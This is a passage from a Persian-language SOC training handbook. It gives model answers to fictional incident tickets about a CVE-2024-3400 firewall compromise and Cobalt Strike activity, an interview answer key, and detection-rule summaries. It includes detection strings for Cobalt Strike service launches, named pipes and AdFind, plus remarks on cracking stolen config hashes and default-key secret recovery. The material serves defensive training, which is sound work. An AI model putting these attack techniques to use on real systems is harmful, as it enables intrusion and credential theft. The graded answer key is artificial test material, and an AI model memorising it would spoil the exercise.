‏AdFind.exe یا `objectcategory=computer` در command line.
اتصال به 203.0.113.166 در Zeek روی B-NSM1، از همه‌ی hostها، از جمله hostهای بدون agent.
‏logon های svc-pan-ldap و vpn.partner در 60 روز.
تغییر تنظیم Defender (5001، 5007) روی همه‌ی hostها.

**سؤال باز که به T-2122 می‌رود**

رمز vpn.partner و svc-pan-ldap از کجا لو رفت؟
دو حساب، هر دو در پیکربندی فایروال ذخیره شده‌اند.

**detection**

‏rule ‏102035 : ‏7045 با الگوی `%COMSPEC% /b /c start /b /min powershell`. level 15.
‏rule ‏102036 : ‏rundll32.exe بدون آرگومان.
‏rule ‏102037 : ‏AdFind.
‏rule ‏102040 : ‏logon حساب bind دستگاه از هر IP جز خود دستگاه.
‏Sigma : ‏pipe های پیش‌فرض Cobalt Strike.

**درس**

موقعیت : ‏alert «Defender خاموش شد» ساعت 4 صبح آخر هفته.
‏junior : ‏alert را یک مشکل پیکربندی می‌بیند، Defender را روشن می‌کند و scan می‌زند.
‏senior : می‌پرسد «چه کسی خاموشش کرد؟» و process والد را تا اولین قدم مهاجم دنبال می‌کند. خاموش کردن دفاع، مرحله‌ی آخر قبل از اثر است.
درس : ‏alert تضعیف دفاع را هیچ‌وقت تنها نبند. همیشه بپرس چه چیزی قبلش آمد و چه چیزی بعدش می‌آید.

---

### پاسخ T-2122

**قدم‌های بررسی**

1. دستور triage ‏ADM-N را با دستور advisory مقایسه کن :
   - فقط `gpsvc.log` را گشت، نه `gpsvc.log*`. فایل‌های چرخیده بیرون ماندند.
   - ‏regex را عوض کرد و فقط `../` را دنبال کرد.
   - شواهد 02-20 و 02-25 در `gpsvc.log.1` و `gpsvc.log.2` بودند.
2. همان دستور advisory را روی همه‌ی فایل‌ها اجرا کن (E3).
3. سطح سوءاستفاده را از ترکیب evidence دربیاور :
   - ‏02-20 از 192.0.2.231 : فایل خالی ساخته و با GET ‏0 بایتی چک شد. ‏Level 1، تست.
   - ‏02-25 از 198.51.100.233 : ساخت فایل در مسیر وب، دو اجرای دستور، و GET همان فایل با 61,882 بایت. اندازه‌ی running-config.xml روی دستگاه 61,874 بایت است. تفاوت 8 بایتی را نمی‌توانم توضیح بدهم. ممکن است تفاوت شمارش بایت در log یا تغییر کوچک config بعد از آن روز باشد. ‏Level 2، کپی فایل به مسیر قابل‌دسترس از وب. با اطمینان متوسط تا بالا.
4. پیکربندی را بخوان : حساب محلی vpn.partner با hash، و bind-password حساب svc-pan-ldap که با master key پیش‌فرض رمز شده است. هر کسی که config را دارد، این secret ها را هم دارد. hash را offline می‌شکند و رمز bind را با master key پیش‌فرض باز می‌کند. جزئیات این دومی را از مستند PAN-OS چک کن (بخش جزئیات نامطمئن).
5. ‏timeline را با T-2121 وصل کن.
6. قبل از 02-19 را نمی‌بینی. دستگاه از 2024 در KEV بود و تا 2027-02-27 ‏patch نشد. نبود log قبل از 02-19 یعنی «نامعلوم»، نه «اتفاقی نیفتاده».

**timeline**

| زمان (UTC) | رخداد | evidence |
|---|---|---|
| 2024-04-12 | ‏CVE-2024-3400 به KEV اضافه شد | L2-09 |
| تا 2027-02-19 | نامعلوم. log روی دستگاه نیست | – |
| 2027-02-20 11:02 | ‏Level 1، تست از 192.0.2.231 | ‏E3، E4 |
| 2027-02-24 | اسکن L2-09، یافته‌ی F001 | L2-09 |
| 2027-02-25 02:14 تا 02:21 | ‏Level 2 از 198.51.100.233 | E3 |
| 2027-02-25 02:19:40 | دانلود فایل 61,882 بایتی | E4 |
| 2027-02-27 20:40 | ‏triage ناقص | E1 |
| 2027-02-27 21:10 | ‏hotfix | E1 |
| 2027-03-04 22:11 | اولین ورود vpn.partner از 198.51.100.212 | ‏T-2121 E6 |
| 2027-03-11، 03-19 | ورودهای بعدی | ‏T-2121 E6 |
| 2027-03-26 21:58 | ورود و شروع فعالیت T-2121 | ‏T-2121 E1 |

**تصمیم درباره‌ی دستگاه**

حداقل Level 2 است. Level 3 را نمی‌توانی رد کنی : دستگاه سه سال در معرض بود و بیشتر آن دوره log ندارد.
طبق خلاصه‌ی راهنمای سازنده، Level 2 یعنی hotfix و private data reset. Level 3 یعنی factory reset.
منابع می‌گویند private data reset دیسک سیستم را پاک نمی‌کند.
تصمیم پیشنهادی : با این سابقه، factory reset را پیشنهاد بده، و دستگاه را از config پاک و بازبینی‌شده بازسازی کن. تصمیم نهایی را مشتری با پشتیبانی سازنده می‌گیرد.
قبل از reset ‏tech support file و همه‌ی log ها را به‌عنوان evidence با hash نگه دار.

**فهرست secret هایی که باید عوض شوند**

همه‌ی چیزهایی که در running-config هست :
حساب‌های محلی فایروال، از جمله vpn.partner و admin ها.
رمز bind ‏LDAP (svc-pan-ldap)، و بازبینی عضویتش در B-ServerAdmins. این حساب فقط حق خواندن LDAP لازم دارد.
‏secret های RADIUS و TACACS اگر هست.
‏pre-shared key های IPsec.
کلید خصوصی گواهی‌های پورتال و gateway، و صدور گواهی تازه.
‏API key ها و community های SNMP.
‏master key دستگاه، با الگوریتم قوی.
و چون مهاجم از 03-04 داخل بوده و svc-pan-ldap روی همه‌ی سرورها admin بوده، هر credential ای که روی آن سرورها cache شده است.

**verdict**

‏true positive : ‏root cause ‏T-2121.
‏severity ‏P1.
اطمینان : بالا برای «config دزدیده شد و secret هایش استفاده شد». متوسط برای تاریخ دقیق اولین سوءاستفاده.

**attack chain**

‏T1190 : ‏CVE-2024-3400 روی GlobalProtect.
‏T1059.004 : اجرای دستور روی دستگاه.
‏T1005 و T1552.001 : کپی running-config و credential داخلش.
‏T1110.002 : شکستن hash ‏vpn.partner.
‏T1078.003 : ورود با حساب محلی فایروال.
‏T1133 : ‏VPN به‌عنوان مسیر ورود.
ادامه در T-2121.

**detection**

‏Sigma ‏SigmaHQ برای CVE-2024-3400 روی gpsvc.log، که شکل‌های encode‌شده‌ی traversal را هم پوشش می‌دهد.
‏Sigma این فصل : ورود GlobalProtect با حساب local-database بیرون از ساعت کاری و از IP خارج از baseline آن حساب.
‏rule ‏102040 از T-2121 هم این‌جا کمک می‌کرد.

**درس برای مدل L2-09**

مدل L2-09 درست بود : ‏KEV و رو به اینترنت یعنی P1 با forensic triage در روز اول.
مشکل در اجرا بود : ‏triage به یک دستور ناقص تقلیل پیدا کرد و «patch شد» با «تمیز است» یکی گرفته شد.
‏patch فقط در را می‌بندد. کسی را که قبلاً وارد شده بیرون نمی‌کند.
برای هر دارایی KEV و رو به اینترنت که مدت طولانی patch نشده، فرض را compromise بگذار تا خلافش ثابت شود.

**درس**

موقعیت : ‏edge device با CVE در KEV، ‏patch شده، و grep که چیزی نشان نداده.
‏junior : ‏patch را پایان کار و grep خالی را اثبات سلامت می‌گیرد.
‏senior : دستور را با advisory مقایسه می‌کند، فایل‌های چرخیده را می‌گردد، به پنجره‌ی retention فکر می‌کند و همه‌ی secret های config را سوخته فرض می‌کند.
درس : ‏patch ‏remediation نیست. روی edge device سوءاستفاده‌شده، config را دزدیده‌شده فرض کن.

---

## پاسخ‌نامه‌ی مصاحبه

### مصاحبه‌ی 1 : ‏Shimcache و rebuild [L2]

**پاسخ نمونه**

اول rebuild را نگه می‌دارم. هنوز چیزی ثابت نشده است.
‏timestamp ‏Shimcache زمان LastModified فایل است، نه زمان اجرا. تاریخ 2022 احتمالاً از داخل آرشیو آمده است.
‏flag ‏Executed روی Windows 10 و 11 محل بحث است. آن را سرنخ می‌گیرم، نه اثبات.
بعد دنبال mechanism مستقل می‌گردم : Prefetch، Amcache، BAM، Sysmon 1 یا 4688، و log آنتی‌ویروس.
اگر دو منبع مستقل اجرا را نشان دادند، می‌پذیرم و scope می‌گیرم. اگر نه، ادعا رد است.
در هر حالت می‌پرسم فایل چطور به آن‌جا رسید و چه چیز دیگری اجرا شد.

**مصاحبه‌گر واقعاً چه می‌سنجد**

این‌که معنای هر timestamp را بدانی و یک artifact را با اثبات یکی نگیری.

**پاسخ ضعیف**

‏«Shimcache می‌گوید اجرا شده، پس ماشین آلوده است و rebuild می‌کنیم.»
ضعیف است چون هم معنای timestamp را غلط می‌خواند، هم بدون evidence مستقل تصمیم پرهزینه می‌گیرد، هم با rebuild شواهد را از بین می‌برد.

**سؤال بعدی محتمل**

‏«روی Windows Server اگر Prefetch نباشد چه می‌کنی؟»
جواب کوتاه : ‏Prefetch روی Server به‌طور پیش‌فرض خاموش است. سراغ Sysmon و 4688، Amcache، BAM، SRUM، و log سرویس‌ها و EDR می‌روم و اطمینان را پایین‌تر می‌نویسم.

---

### مصاحبه‌ی 2 : ‏Kerberoasting با حساب RC4-only [L2]

**پاسخ نمونه**

برای این حساب RC4 عادی است، پس etype این‌جا چیزی را از چیزی جدا نمی‌کند.
سراغ شاخص دیگر می‌روم : آیا درخواست‌کننده بعد از گرفتن ticket به خود سرویس وصل شد؟ با Zeek یا log سرور سرویس چک می‌کنم.
آیا این کاربر قبلاً برای این SPN ticket گرفته است؟
روی host درخواست‌کننده، PowerShell 4104 و process tree را می‌خوانم.
اگر ticket گرفته شد و استفاده نشد، Kerberoasting فرض می‌کنم و رمز حساب سرویس را فوراً عوض می‌کنم، چون crack کردن offline است و من آن را نمی‌بینم.
استثنای کامل حساب از rule را قبول نمی‌کنم. استثنا را به hostهای کلاینت اپ محدود می‌کنم.

**مصاحبه‌گر واقعاً چه می‌سنجد**

این‌که وقتی یک شاخص بی‌اثر شد، شاخص بعدی را پیدا کنی، و بدانی Kerberoasting یک مسابقه‌ی زمانی است.

**پاسخ ضعیف**

‏«RC4 برای این حساب عادی است و threshold هم رد نشده، پس FP است.»
ضعیف است چون مهاجم دقیقاً حساب‌های RC4 را هدف می‌گیرد و یک ticket کافی است.

**سؤال بعدی محتمل**

‏«اصلاح ریشه‌ای چیست؟»
جواب کوتاه : ‏gMSA یا رمز تصادفی طولانی، ‏AES-only با reset رمز بعد از تغییر encryption type، و honeytoken که RC4 را بپذیرد.

---

### مصاحبه‌ی 3 : ‏DCSync از حساب MSOL_ [L3]

**پاسخ نمونه**

چون نام حساب چیزی را ثابت نمی‌کند. اگر مهاجم credential حساب connector را از سرور Entra Connect بیرون بکشد، با همان نام DCSync می‌کند.
اولین چیز : منبع. ‏SubjectLogonId در 4662 را به 4624 وصل می‌کنم و IpAddress و AuthenticationPackageName را می‌بینم.
با baseline مقایسه می‌کنم : این حساب باید فقط از سرور sync و معمولاً با Kerberos بیاید.
‏Zeek ‏dce_rpc یا IDS را هم برای DRSUAPI از همان منبع چک می‌کنم.
اگر منبع جای دیگری است، P1 است : ‏krbtgt را سوخته فرض می‌کنم و سرور sync را مثل DC ‏Tier 0 می‌بینم.

**مصاحبه‌گر واقعاً چه می‌سنجد**

فهم این‌که استثنا باید به منبع گره بخورد، و این‌که سرور Entra Connect جزو Tier 0 است.

**پاسخ ضعیف**

‏«MSOL_ حساب Microsoft است، استثنا داریم، رد می‌شوم.»
ضعیف است چون دقیقاً همان نقطه‌ی کوری را تکرار می‌کند که مهاجم از آن استفاده می‌کند.

**سؤال بعدی محتمل**

‏«اگر password hash sync خاموش باشد، این حساب replication لازم دارد؟»
جواب کوتاه : طبق مستند Microsoft و ارزیابی MDI، حقوق replication برای PHS لازم است. بدون PHS باید بررسی شود و اگر لازم نیست، حذف شود. جزئیات را در مستند فعلی چک کن.

---

### مصاحبه‌ی 4 : ‏reimage و ورود دوباره [L2]

**پاسخ نمونه**

اول حساب را مهار می‌کنم : غیرفعال، reset رمز، بستن session ها.
بعد توضیح می‌دهم چرا اتفاق افتاد : ‏reimage ماشین را پاک کرد، رمز را نه.
‏evidence را خارج از endpoint جمع می‌کنم : ‏log های DC، ‏Zeek و PCAP روی sensor، ‏flow روتر، ایمیل روی سرور ایمیل، alert های قبلی SIEM.
نمونه را از PCAP بیرون می‌کشم، قبل از این‌که retention آن را پاک کند، و triage می‌کنم.
هر ادعا را با سطح اطمینانش می‌نویسم. جایی که evidence رفته، می‌گویم «نامعلوم».
در آخر قاعده‌ی «بدون تأیید SOC، ‏reimage ممنوع» را به runbook ‏helpdesk اضافه می‌کنم.

**مصاحبه‌گر واقعاً چه می‌سنجد**

این‌که در نبود endpoint دست‌خالی نمانی، و بین پاک کردن ماشین و باطل کردن credential فرق بگذاری.

**پاسخ ضعیف**

‏«ماشین پاک شده، evidence نداریم. فقط رمز را عوض می‌کنیم.»
ضعیف است چون evidence شبکه و ایمیل را نادیده می‌گیرد و هیچ درسی به فرایند برنمی‌گرداند.

**سؤال بعدی محتمل**

‏«اگر PCAP نداشتی؟»
جواب کوتاه : ‏Zeek ‏files.log ‏hash را دارد. با آن در منابع intel یا روی سرور ایمیل و proxy دنبال نمونه می‌گردم. بدون نمونه، قابلیت‌ها را «نامعلوم» می‌نویسم و scope را بر اساس رفتار شبکه می‌گیرم.

---

### مصاحبه‌ی 5 : ‏edge device در KEV [L3]

**پاسخ نمونه**

با بستن پرونده موافق نیستم.
‏patch در را بسته است، نه کسی را که قبلاً وارد شده.
اول دستور grep را با advisory مقایسه می‌کنم : روی همه‌ی فایل‌های چرخیده اجرا شده است؟ ‏regex همان است؟
بعد پنجره‌ی retention را می‌پرسم. سه سال در معرض بودن با چند هفته log یعنی بیشتر دوره «نامعلوم» است.
چون این دستگاه credential و گواهی و کلید دارد، config را دزدیده‌شده فرض می‌کنم و همه‌ی secret ها را عوض می‌کنم.
طبق راهنمای سازنده سطح سوءاستفاده را تعیین می‌کنم. با این سابقه factory reset را پیشنهاد می‌دهم.
در آخر ورودهای VPN را از زمان در معرض بودن به بعد، با baseline هر حساب، مرور می‌کنم.

**مصاحبه‌گر واقعاً چه می‌سنجد**

فرق patch و remediation، و فکر کردن به پنجره‌ی دید.

**پاسخ ضعیف**

‏«patch شده و IOC ای پیدا نشد، پس تمام است.»
ضعیف است چون «پیدا نشد» را با «نبود» یکی می‌گیرد و secret های config را فراموش می‌کند.

**سؤال بعدی محتمل**

‏«به مشتری چطور توضیح می‌دهی که هزینه‌ی factory reset و عوض کردن همه‌ی secret ها لازم است؟»
جواب کوتاه : با زبان ریسک : «نمی‌توانیم ثابت کنیم دستگاه تمیز است. هزینه‌ی reset چند ساعت قطعی برنامه‌ریزی‌شده است. هزینه‌ی اشتباه، یک مهاجم با کلید VPN شما است.»

---

## افزوده‌ها

**افزوده** : اسکریپت `L2-11-tz-normalize.py`.
دلیل : ‏T-2112 نشان داد ساختن timeline دستی از منابع با منطقه‌ی زمانی متفاوت خطاساز است. اسکریپت هر ردیف را با منطقه‌ی زمانی منبعش به UTC می‌برد، syslog بدون سال را با `--year` می‌پذیرد، و منطقه‌ی اصلی را کنار ستون UTC نگه می‌دارد.
اجرا روی SRV-LNX01 یا WS01 با Python 3.9 به بالا : `python3 L2-11-tz-normalize.py T-2112-raw.csv T-2112-utc.csv --year 2027`. تأیید : ردیف 4663 باید 2027-03-08T07:12:40Z شود.

**افزوده** : برگه‌ی امتیاز `L2-11-scoring-sheet.md`.
دلیل : دروازه‌ی L2 در سرفصل عدد 80 درصد را دارد. بدون معیار مکتوب، خودارزیابی سخاوتمندانه می‌شود.

**افزوده** : ‏`L2-11-wazuh-rules.xml` با rule‌هایی که جای خالی هر ticket را پر می‌کنند (102000 تا 102046)، و `L2-11-sigma-rules.yml` برای منطق‌هایی که در Wazuh مستقیم نوشته نمی‌شوند.
دلیل : بخش «detection» هر پاسخ باید چیزی قابل اجرا داشته باشد، نه فقط توصیف.
فایل CDB لازم : `etc/lists/l211/l211-sync-servers`، `l211-rc4-exception-spn`، `l211-rc4-app-clients`، `l211-device-bind-accounts`، `l211-device-ips`. محتوای نمونه در سرآیند فایل rule آمده است.

**افزوده** : قاعده‌ی runbook ‏rollback.
بعد از هر rollback به snapshot، هر credential ای که بعد از زمان snapshot سوخته اعلام شده دوباره عوض شود.
دلیل : ‏T-2117. ‏rollback ‏SRV-LNX01 رمز سوخته‌ی analyst را برگرداند.
پیشنهاد : این قاعده را به PB-01 در L2-01 (قدم F) اضافه کن.

**افزوده** : دروازه‌ی reimage در runbook ‏helpdesk.
هر مورد مشکوک به بدافزار : تماس با SOC، صبر 30 دقیقه برای collection، و reset رمز اگر کاربر رمزی وارد کرده است.
دلیل : ‏T-2120.

**افزوده** : پیشنهاد اصلاح برای فصل‌های قبلی، بدون تغییر آن فصل‌ها.
‏BASE-03، rule ‏100303 : استثنای `^MSOL_|^AAD_` بر اساس نام است. ‏rule ‏102020 این فصل جبرانش می‌کند. در بازنویسی BASE-03 استثنا را به منبع گره بزن.
‏L2-05، SID ‏1130050 و 1130051 : فقط hex را می‌گیرند. ‏T-2114 نشان داد base32 از آن رد می‌شود. یک SID مستقل از الفبا و یکی برای qtype ‏NULL اضافه کن.
‏L2-03، rule ‏102310 : فهرست process های «غیرشبکه‌ای» را با dllhost بدون `/Processid` تکمیل کن، یا به rule ‏102030 تکیه کن.

**افزوده** : بلوک پیشنهادی برای `HANDBOOK_STATE.md`.

```text
### L2-11
- Type: T-shoot, 12 tickets T-2111..T-2122, covers L2-01..L2-10. No new tools installed.
- Lab additions (assumed, for tickets only): SYNC01 10.10.10.12 agent 007 (Entra Connect Sync 2.5.x, PHS; connector MSOL_7c1e4a92b05d);
  svc-report (SPN HTTP/reports.corp.internal, msDS-SupportedEncryptionTypes 4); WS02 re-enrolled as agent 008 after reimage (T-2120);
  delegation t.upd-metrics.test -> 10.10.99.5.
- Client B additions (assumed): domain clientb.internal, B-SIEM1 10.20.20.40, B-NSM1 10.20.20.41, GP pool 10.20.200.0/24,
  CHG-2027-019 (monitoring), CHG-2027-015 (PAN-OS hotfix 2027-02-27 21:10Z), svc-pan-ldap, vpn.partner, C2 203.0.113.166.
- Client C (new, T-2112 only): clientc.internal, C-RTR01 203.0.113.5, VPN pool 172.16.60.0/24, C-FS01 10.30.0.20.
- Versions: Wazuh 4.14.11, SO 2.4.211, Sysmon 15.21/4.91, Volatility 3 2.28.2, ATT&CK v20.1.
- Rule IDs: Wazuh 102000-102046 (L2-11 uses 102000-102099; L2-10 has none). Sigma ids c1a7e5d2-11a0-4b2e-9f01-2011000000NN.
- Files: L2-11-l2-incident-tickets.md, L2-11-wazuh-rules.xml, L2-11-sigma-rules.yml, L2-11-tz-normalize.py, L2-11-scoring-sheet.md.
- Uncertain: see chapter section "جزئیات نامطمئن" (Shimcache flag, Sysmon 25 coverage, UAL UpdateInboxRules format, PAN-OS log/config syntax, Wazuh parent IDs).
```

**افزوده** : مقایسه با baseline.
این prompt بررسی baseline نخواسته بود. نسخه‌های این فصل همان نسخه‌های ثبت‌شده در فصل‌های قبل‌اند و تغییری ندادم.
یک نکته‌ی دیدشده : Microsoft اعلام کرده سرویس sync در Entra Connect از 2026-09-30 برای نسخه‌های پایین‌تر از 2.5.79.0 کار نمی‌کند. برای همین SYNC01 را 2.5.x فرض کردم.

---

## منابع بررسی‌شده

| منبع | چه چیزی را تأیید کرد |
|---|---|
| ‏[Velociraptor : Windows.Registry.AppCompatCache](https://docs.velociraptor.app/artifact_references/pages/windows.registry.appcompatcache) | خواندن flag اجرا در Windows 10 به بعد از چهار بایت آخر ورودی |
| ‏[Cyber Triage درباره‌ی Shimcache](https://www.cybertriage.com/?p=27792) | به‌روزرسانی AppCompatCacheParser برای flag، و این‌که مقدار 1 فقط احتمال است |
| ‏[Binalyze KB : AppCompatCache](https://kb.binalyze.com/air/features/acquisition/acquisition-profiles/windows-collections/appcompatcache) | دیدگاه مخالف : حضور در cache فقط حضور فایل است |
| ‏[Magnet Forensics : ShimCache vs AmCache](https://www.magnetforensics.com/blog/shimcache-vs-amcache-key-windows-forensic-artifacts/) | لزوم تأیید با artifact دیگر |
| ‏[Microsoft Learn : Entra Connect accounts and permissions](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) | ساخت خودکار حساب MSOL_ در نصب express و حقوق آن |
| ‏[Microsoft Learn : MDI، حذف حقوق replication غیرلازم حساب connector](https://learn.microsoft.com/en-us/defender-for-identity/remove-replication-permissions-microsoft-entra-connect) | سرور Entra Connect هدف اصلی است، حقوق replication برای PHS لازم است |
| ‏[Microsoft Learn : Entra Connect version history](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-version-history) | توقف sync برای نسخه‌های زیر 2.5.79.0 از 2026-09-30 و تغییر رفتار ABA |
| ‏[Tenable : Directory Synchronization Accounts](https://tenable.com/blog/despite-recent-security-hardening-entra-id-synchronization-feature-remains-open-for-abuse) | ریسک نقش‌های sync در Entra. فقط برای رفتار، نه مرجع رسمی |
| ‏[Microsoft KB5073381](https://support.microsoft.com/kb/5073381) و [Windows Server blog : Beyond RC4](https://www.microsoft.com/windows-server/blog/2025/12/03/beyond-rc4-for-windows-authentication/) | حذف تدریجی RC4 از پیش‌فرض KDC در 2026، فعال کردن صریح RC4 با msDS-SupportedEncryptionTypes، رویدادهای KDCSVC ‏201 تا 209. تاریخ‌ها در منابع با هم نمی‌خوانند |
| ‏[Volatility 3 : hollowprocesses source](https://volatility3.readthedocs.io/en/latest/_modules/volatility3/plugins/windows/malware/hollowprocesses.html) | نام `windows.malware.hollowprocesses` و سه بررسی آن : load address، حفاظت اجرایی، حفاظت DLL |
| ‏[HollowFind](https://github.com/monnappa22/HollowFind) و [مقاله‌ی Black Hat Asia 2017](https://www.blackhat.com/docs/asia-17/materials/asia-17-KA-What-Malware-Authors-Don't-Want-You-To-Know-Evasive-Hollow-Process-Injection-wp.pdf) | مقایسه‌ی PEB و VAD برای تشخیص hollowing |
| ‏[Splunk Research : Cobalt Strike named pipes](https://research.splunk.com/endpoint/5876d429-0240-4709-8b93-ea8330b411b5) و [Splunk blog](https://www.splunk.com/en_us/blog/security/named-pipe-threats.html) | ‏Sysmon 17 و 18 و فهرست pipe های پیش‌فرض : postex_، MSSE-، msagent_ |
| ‏[WithSecure Labs : pipe analysis](https://labs.withsecure.com/blog/detecting-cobalt-strike-default-modules-via-named-pipe-analysis) | ‏pipe های ماژول‌های پیش‌فرض |
| ‏[Microsoft Purview : identify mailbox rules](https://learn.microsoft.com/purview/audit-log-identify-mailbox-rules) | ‏operation های New-InboxRule، Set-InboxRule، Remove-InboxRule |
| ‏[Splunk : Hunting M365 Invaders](https://www.splunk.com/en_us/blog/security/hunting-m365-invaders-dissecting-email-collection-techniques.html) و [Red Canary](https://redcanary.com/blog/threat-detection/email-forwarding-rules/) | ‏UpdateInboxRules برای EWS و Outlook، جزئیات در OperationProperties |
| ‏[Azure update : domain fronting](https://azure.microsoft.com/updates/general-availability-domain-fronting-update-on-azure-front-door-and-azure-cdn/) و [Wikipedia : Domain fronting](https://wikipedia.com/wiki/Domain_fronting) | مسدود شدن domain fronting در Azure (2022 و 2024)، Google و Amazon (2018) |
| ‏[Palo Alto : More on CVE-2024-3400](https://www.paloaltonetworks.com/blog/2024/04/more-on-the-pan-os-cve/) و [Unit 42 threat brief](https://unit42.paloaltonetworks.com/cve-2024-3400/) | وجود دستور بررسی روی دستگاه و رفتار مهاجم |
| ‏[Expel](https://expel.com/blog/mdr-insights-how-our-soc-identified-responded-to-cve-2024-3400/) و [on2it](https://on2it.net/?p=281677) | شکل خط‌های gpsvc.log در `/var/log/pan/` و مسیرهای مهم برای جمع‌آوری. فقط برای رفتار مشاهده‌شده |
| ‏[SigmaHQ rule برای CVE-2024-3400](https://detection.fyi/sigmahq/sigma/emerging-threats/2024/exploits/cve-2024-3400/paloalto_globalprotect_exploit_cve_2024_3400_command_injection/) | پوشش شکل‌های encode‌شده‌ی traversal |
| ‏[CERT-EU 2024-037](https://cert.europa.eu/publications/security-advisories/2024-037/)، [The Hacker News](https://thehackernews.com/2024/04/palo-alto-networks-outlines-remediation.html) و [Palo Alto community](https://live.paloaltonetworks.com/t5/threat-vulnerability-discussions/cve-2024-3400-unit42-threat-brief-private-data-reset/td-p/584580) | سطح‌های 0 تا 3 و اقدام هر سطح، و این‌که private data reset دیسک را پاک نمی‌کند |
| فصل‌های L1-03 تا L2-10 همین handbook | نام‌ها، آدرس‌ها، rule ID ها، پرونده‌های INC-2027-001 تا INC-2027-007، دارایی‌ها و یافته‌های مشتری B |

---

## جزئیات نامطمئن

این‌ها را در lab یا در مستند رسمی چک کن.

1. معنای ستون Executed ‏AppCompatCacheParser روی Windows 11 24H2، و این‌که دقیقاً چه رخدادی بدون اجرا ورودی Shimcache می‌سازد (نمایش پوشه، اسکن، Properties). منابع اختلاف دارند.
2. نام دقیق ستون‌های CSV در AppCompatCacheParser نسخه‌ی 2026.11.
3. شکل فیلدهای event ‏1116 و 1117 در Defender، به‌ویژه پیشوند `file:_` در Path.
4. ‏ID ‏rule های built-in ‏Wazuh برای Defender، قطع agent و 4663. در manager خودت با wazuh-logtest ببین.
5. پیش‌فرض `dateFormat:tz` در dashboard ‏Wazuh 4.14 (فرض : Browser).
6. این‌که «Save All Events As» در Event Viewer زمان را به وقت محلی می‌نویسد. روی Server 2019 تست کن.
7. شکل خط‌های log ‏L2TP و IPsec در RouterOS 7.x.
8. رفتار KDC بعد از فازهای حذف RC4 در 2026 برای حسابی با `msDS-SupportedEncryptionTypes` برابر 4. تاریخ فازها در KB5073381 و blog ها با هم نمی‌خواند.
9. این‌که برای این حالت رویداد KDCSVC ثبت می‌شود یا نه، و با کدام ID.
10. گزینه‌ی ابزارهای عمومی Kerberoasting برای هدف گرفتن فقط حساب‌های RC4. نام دقیق گزینه را چک نکردم.
11. این‌که Sysmon 22 برای DNS با socket خام هیچ رکوردی نمی‌سازد، و این‌که پیکربندی sysmon-modular رویداد 3 را برای UDP/53 نگه می‌دارد یا حذف می‌کند.
12. نام فیلد `ja4` در Zeek و در دسترس بودن package ‏JA4 روی Security Onion 2.4. مقدارهای JA4 ساختگی‌اند.
13. ‏regex دقیق SID ‏1130050 در L2-05. فرض این فصل : فقط hex.
14. کدام IP در sign-in های device code flow در رکورد interactive و کدام در non-interactive ثبت می‌شود.
15. کلیدها و مقدارهای OperationProperties در UpdateInboxRules (RuleOperation، RuleActions) و ClientInfoString برای کلاینت EWS. رکوردهای E5 در T-2116 ساختگی و ساده شده‌اند.
16. ‏appId ‏`d3590ed6-52b3-4102-aeff-aad2292ab01c` برای Microsoft Office. از حافظه است.
17. این‌که تغییر رمز در Entra refresh token های موجود را باطل می‌کند یا revoke جداگانه لازم است. در هر حالت revoke را صریح انجام بده.
18. قالب دقیق نام حساب MSOL_ (طول پسوند).
19. پروتکل احراز هویت حساب connector در حالت عادی (فرض : Kerberos) و فاصله‌ی دقیق PHS (فرض : 2 دقیقه).
20. نام تابع `Get-AADIntSyncCredentials` در AADInternals و این‌که چه credential هایی برمی‌گرداند.
21. ‏technique مناسب ATT&CK برای استخراج credential از پیکربندی Entra Connect. ‏T1555 نزدیک‌ترین است، نه قطعی.
22. نام operation ها در Zeek ‏dce_rpc برای DRSUAPI.
23. ‏parent ID های Wazuh : ‏60106 برای 4624، ‏61605 برای Sysmon 3، ‏61613 برای Sysmon 11، ‏61650 برای Sysmon 22، ‏61138 برای 7045. فقط 61603 در فصل‌های قبل تأیید شده است.
24. این‌که یک rule ‏Wazuh می‌تواند دو `<list>` داشته باشد، و پشتیبانی `negate="yes"` روی `<field>` در 4.14.
25. وضعیت فعلی domain fronting در CloudFront و Cloudflare.
26. وجود T1665 ‏(Hide Infrastructure) با همین ID در v20.1.
27. توانایی PAN-OS برای URL filtering بر اساس SNI بدون decrypt در نسخه‌ی مشتری.
28. ستون‌های خروجی `windows.malware.hollowprocesses` و `windows.vadinfo`، و طول ImageFileName در psscan. خروجی‌های T-2119 ساختگی‌اند.
29. چرا Sysmon 25 در این گونه‌ی hollowing ثبت نمی‌شود. باید با Atomic ‏T1055.012 تست شود. شماره‌ی test را هم چک کن.
30. تنظیم archives در Wazuh و اثرش روی indexer (logall، logall_json و تنظیم filebeat).
31. رفتار enrollment ‏Wazuh با نام تکراری agent (گزینه‌های force).
32. ‏retention واقعی PCAP روی so01. به حجم دیسک بستگی دارد.
33. الگوی ImagePath، پیشوند base64، نام pipe ‏postex و spawnto پیش‌فرض Cobalt Strike در نسخه‌های فعلی. همه قابل تغییرند.
34. معنای دقیق Defender ‏5001 و 5007 در نسخه‌ی فعلی.
35. زیرتکنیک T1685 برای غیرفعال کردن Defender در v20.1.
36. قالب خط‌های gpsvc.log، مسیر `/ssl-vpn/hipreport.esp` و متن دقیق دستور grep در advisory. منابع ثانویه آن را کمی متفاوت نقل کرده‌اند.
37. ‏syntax دستورهای set برای local-user-database و پروفایل LDAP در PAN-OS 10.2، و امکان باز کردن secret ها با master key پیش‌فرض.
38. اختلاف 8 بایتی بین اندازه‌ی فایل دانلودشده و running-config در T-2122. ساختگی است و عمداً توضیح قطعی ندارد.
39. نبود DST در تهران از 2022 به بعد. فصل‌های قبل همین را گفته‌اند. با tzdata سیستم خودت چک کن.
40. نام فیلدهای GlobalProtect log در syslog و ستون‌های خروجی RITA v5.
41. وجود شرط «authentication flows» در Conditional Access برای مسدود کردن device code flow با لایسنس P1.

